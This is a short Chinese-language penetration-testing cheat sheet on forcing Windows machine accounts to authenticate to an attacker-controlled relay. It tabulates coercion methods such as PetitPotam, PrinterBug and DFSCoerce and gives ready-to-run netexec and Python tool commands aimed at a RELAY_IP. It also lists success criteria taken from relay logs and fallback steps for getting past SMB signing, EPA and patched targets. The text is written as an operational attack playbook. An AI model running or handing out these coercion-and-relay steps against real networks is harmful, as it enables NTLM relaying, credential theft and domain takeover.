# 强制认证

## 方法对照

| 方法 | 协议 / 端口 | 前提 | 备注 |
| --- | --- | --- | --- |
| PetitPotam | EFSRPC / 445 | 未打补丁或允许匿名 | 目标机器账户 |
| PrinterBug | MS-RPRN / 445 | 打印服务开启 | 稳定，常与中继组合 |
| DFSCoerce | MS-DFSNM / 445 | DFS 服务 | 新系统常用 |
| MSEven | MS-EVEN / 445 | 事件日志服务 | 备选 |
| WebDAV | WebClient / 80 | WebClient 服务启动 | 可绕防火墙 |
| EfsRpc | EFS / 445 | 同 PetitPotam | 变体 |

## 检查与触发

```bash
# 目标是否可达对应 RPC
netexec smb TARGET -u USER -p PASSWORD -M coerce_plus

# 强制认证到中继端
python PetitPotam.py RELAY_IP TARGET
python printerbug.py DOMAIN/USER:PASSWORD@TARGET RELAY_IP
python dfscoerce.py -u USER -p PASSWORD -d DOMAIN RELAY_IP TARGET
```

## 前置检查

- 目标机器账户是否可被强制（域内机器、有 SMB/RPC）
- 中继端能否收到并转发（网络双向可达）
- 目标服务是否要求签名/EPA
- 时间同步（Kerberos 相关后续步骤）

## 判定

- 中继端日志出现 `Authenticating` / 收到 `NTLMSSP` 即触发成立
- 目标接受身份才算利用成立；仅收到认证是 `unverified`

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| RPC 不可达 | 换 445/135/80 上的其它触发方法 |
| 认证到了但目标拒绝 | 查签名/EPA；换中继目标 |
| 触发成功但无中继端 | 检查监听地址与路由，确认不是单网卡 |
| 目标打了补丁 | 换方法，记录补丁级别 |
